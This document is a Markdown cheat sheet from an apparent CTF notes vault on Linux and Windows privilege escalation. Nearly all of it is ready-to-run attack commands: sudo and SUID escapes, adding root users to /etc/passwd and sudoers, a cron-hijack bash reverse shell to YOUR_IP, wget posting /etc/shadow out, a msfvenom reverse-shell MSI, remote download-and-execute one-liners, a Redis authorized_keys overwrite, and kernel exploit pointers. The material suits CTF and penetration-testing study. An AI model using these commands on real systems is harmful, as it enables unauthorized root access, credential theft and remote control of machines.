# 🔺 Hacking Privilege Escalation

> Back to [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]
> Related: [[../01-Recon/Recon-Master]] | [[../06-Reverse/Reverse-Master]] | [[../05-Pwn/Pwn-Master]]

---

## 🧠 PrivEsc Mindset

You have a low-privilege shell. Goal: become **root** (Linux) or **SYSTEM/Administrator** (Windows).

**The checklist is everything.** Work through it systematically. Don't guess — enumerate.

```bash
# First commands on ANY shell
id && whoami && hostname
uname -a
cat /etc/os-release
ip a
cat /etc/passwd | grep -v nologin
```

---

## ⚡ Run LinPEAS First (Linux)

```bash
# Upload and run LinPEAS — does everything automatically
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# If no internet on target:
# On your machine:
python3 -m http.server 8000
# On target:
curl http://YOUR_IP:8000/linpeas.sh | sh
wget http://YOUR_IP:8000/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh

# Save output
./linpeas.sh | tee /tmp/linpeas_output.txt
```

---

## Linux PrivEsc Checklist

### 1. Sudo Rights (Most Common CTF Route)

```bash
sudo -l   # List what you can run as sudo

# Look for:
# (root) NOPASSWD: /usr/bin/vim
# (root) NOPASSWD: /usr/bin/python3
# (ALL : ALL) ALL   ← full sudo

# Check GTFOBins for each: https://gtfobins.github.io
```

```bash
# Common sudo escapes (GTFOBins):

# vim
sudo vim -c ':!/bin/bash'

# python
sudo python3 -c 'import os; os.system("/bin/bash")'

# less / more
sudo less /etc/passwd   → !bash

# man
sudo man man   → !bash

# find
sudo find / -exec /bin/bash \;

# awk
sudo awk 'BEGIN {system("/bin/bash")}'

# nmap (old)
sudo nmap --interactive   → !sh

# env
sudo env /bin/bash

# nano
sudo nano   → Ctrl+R Ctrl+X then: reset; sh 1>&0 2>&0

# tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# wget
sudo wget --post-file=/etc/shadow http://YOUR_IP:8000/   ← exfil /etc/shadow

# zip
sudo zip /tmp/x.zip /etc/passwd -T --unzip-command="sh -c /bin/bash"

# git
sudo git -p help config   → then: !/bin/bash

# tee (write files as root)
echo "root2:x:0:0:root:/root:/bin/bash" | sudo tee -a /etc/passwd
```

### 2. SUID Binaries

```bash
# Find all SUID files
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# Common exploitable SUIDs:
# bash, sh → bash -p (preserves SUID)
# cp → copy /etc/shadow
# find → find / -exec bash -p \;
# vim/vi → vim -c ':py import os; os.execl("/bin/bash","-","bash","-p")'
# nmap → nmap --interactive → !sh
# less/more → less /etc/passwd → !/bin/sh

# Check GTFOBins for SUID column
```

```bash
# Custom SUID binary (reverse engineer it)
# See [[../06-Reverse/Reverse-Master]] — may have hardcoded password or path injection
strings ./suid_binary
ltrace ./suid_binary
strace ./suid_binary
```

### 3. Cron Jobs

```bash
# View cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
cat /var/spool/cron/crontabs/*

# Find running crons
# If pspy not available, watch processes
watch -n 1 "ps aux"

# pspy — monitor processes without root
curl -L https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64 -o /tmp/pspy
chmod +x /tmp/pspy && /tmp/pspy

# Common exploits:
# 1. Writable script called by cron
echo "chmod +s /bin/bash" >> /path/to/cron_script.sh
# Wait for cron → /bin/bash -p

# 2. PATH hijacking (cron uses absolute path but script doesn't)
# If cron runs: /opt/backup.sh which calls "tar" without full path
# And /tmp is in PATH before /bin:
echo '#!/bin/bash\nbash -i >& /dev/tcp/YOUR_IP/4444 0>&1' > /tmp/tar
chmod +x /tmp/tar
# Wait for cron
```

### 4. Writable Files / Paths

```bash
# World-writable files
find / -writable -not -path "*/proc/*" -not -path "*/sys/*" 2>/dev/null

# World-writable directories
find / -writable -type d 2>/dev/null

# Files owned by your group that are interesting
find / -group $(id -gn) 2>/dev/null

# /etc/passwd writable? → Add root user!
echo "hacker:$(openssl passwd -1 hacker):0:0:hacker:/root:/bin/bash" >> /etc/passwd
su hacker  # password: hacker

# /etc/sudoers writable?
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
sudo bash

# /etc/crontab writable?
echo "* * * * * root chmod +s /bin/bash" >> /etc/crontab
```

### 5. Capabilities

```bash
# Find files with capabilities
getcap -r / 2>/dev/null

# Common exploitable capabilities:
# python3 cap_setuid → python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# perl cap_setuid → perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
# vim cap_dac_read_search → vim /etc/shadow
# tar cap_dac_read_search → tar -cvf /tmp/shadow /etc/shadow
# openssl cap_setuid → ...
```

### 6. NFS Mounts (no_root_squash)

```bash
# Check NFS mounts on target
cat /etc/exports
showmount -e TARGET_IP   # From your machine

# If no_root_squash is set:
# Mount from your machine as root
sudo mount -t nfs TARGET_IP:/share /tmp/nfs_mount
# Copy bash, set SUID
sudo cp /bin/bash /tmp/nfs_mount/
sudo chmod +s /tmp/nfs_mount/bash
# On target:
/tmp/nfs_mount/bash -p   # Root shell!
```

### 7. Weak Service Credentials

```bash
# Check running services
ps aux
netstat -tulpn
ss -tulpn

# Local services not accessible from outside
# Port-forward to access locally
ssh -L 3306:127.0.0.1:3306 user@TARGET   # MySQL
ssh -L 6379:127.0.0.1:6379 user@TARGET   # Redis

# Redis (often no auth, runs as root)
redis-cli -h 127.0.0.1
> config set dir /root/.ssh
> config set dbfilename authorized_keys
> set x "\n\nYOUR_PUBLIC_KEY\n\n"
> save
# Now SSH as root

# MySQL with root no-password
mysql -u root
mysql -u root -h 127.0.0.1
```

### 8. Kernel Exploits

```bash
# Last resort — noisy and may crash system
uname -a   # Get kernel version
cat /etc/os-release

# Search for exploits
searchsploit "linux kernel 4.4"
searchsploit "ubuntu 16.04 privilege"

# Common kernel exploits (search by version):
# CVE-2021-4034 (Polkit pkexec) — affects almost all Linux
# CVE-2021-3156 (Sudo Baron Samedit) — sudo < 1.9.5p2
# CVE-2016-5195 (Dirty COW) — kernel < 4.8.3
# CVE-2022-0847 (Dirty Pipe) — kernel 5.8-5.16
```

```bash
# CVE-2021-4034 (pkexec — very reliable)
git clone https://github.com/ly4k/PwnKit
cd PwnKit && make && ./PwnKit

# CVE-2021-3156 (sudo)
sudo --version   # Check if <1.9.5p2
git clone https://github.com/blasty/CVE-2021-3156
```

---

## Windows PrivEsc (If Relevant)

### Quick Enum

```powershell
# Basic info
whoami
whoami /priv
whoami /groups
net user %username%
net localgroup administrators
systeminfo

# Running services
Get-Service | Where-Object {$_.Status -eq "Running"}
sc query

# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

# Weak service permissions
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Authenticated Users" *
```

### WinPEAS

```powershell
# Download and run WinPEAS
# From your machine:
python3 -m http.server 8000

# On target:
certutil -urlcache -f http://YOUR_IP:8000/winpeas.exe winpeas.exe
.\winpeas.exe

# Or PowerShell download
IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP:8000/winpeas.ps1')
```

### Common Windows PrivEsc

```powershell
# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# If both = 1 → generate malicious .msi
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi -o evil.msi
msiexec /quiet /qn /i evil.msi

# SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege
# Use PrintSpoofer or GodPotato
.\PrintSpoofer64.exe -c "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "cmd /c whoami"

# Service binary replacement (if writable)
sc qc VulnerableService   # Get binary path
copy evil.exe "C:\path\to\service.exe"
sc stop VulnerableService && sc start VulnerableService

# Stored credentials
cmdkey /list
runas /savecred /user:administrator "cmd /k whoami"

# Registry stored creds
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

---

## Stabilise Shell Before PrivEsc

```bash
# Always stabilise first
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 50 cols 200

# Or use socat for fully interactive shell
# Your machine:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:YOUR_IP:4444
```

---

## Quick Reference: PrivEsc Decision Tree

```
Got low-priv shell?
│
├── sudo -l → any binary listed? → GTFOBins it
│
├── SUID binaries? → find / -perm -4000 → GTFOBins it
│
├── Cron running writable script? → append reverse shell
│
├── Writable /etc/passwd? → add root user
│
├── Interesting capabilities? → getcap -r /
│
├── Services running as root locally? → Redis, MySQL, etc.
│
├── NFS no_root_squash? → copy SUID bash
│
├── Kernel old? → searchsploit kernel version
│
└── Nothing? → Run LinPEAS and read ALL output carefully
```

---

## 🔗 Continue to...

- [[../10-Methodology/CTF-Methodology]] — Full workflow
- [[../06-Reverse/Reverse-Master]] — Reverse SUID binaries
- [[../05-Pwn/Pwn-Master]] — Exploit custom binaries
- [[../01-Recon/Recon-Master]] — Recon feeds into PrivEsc
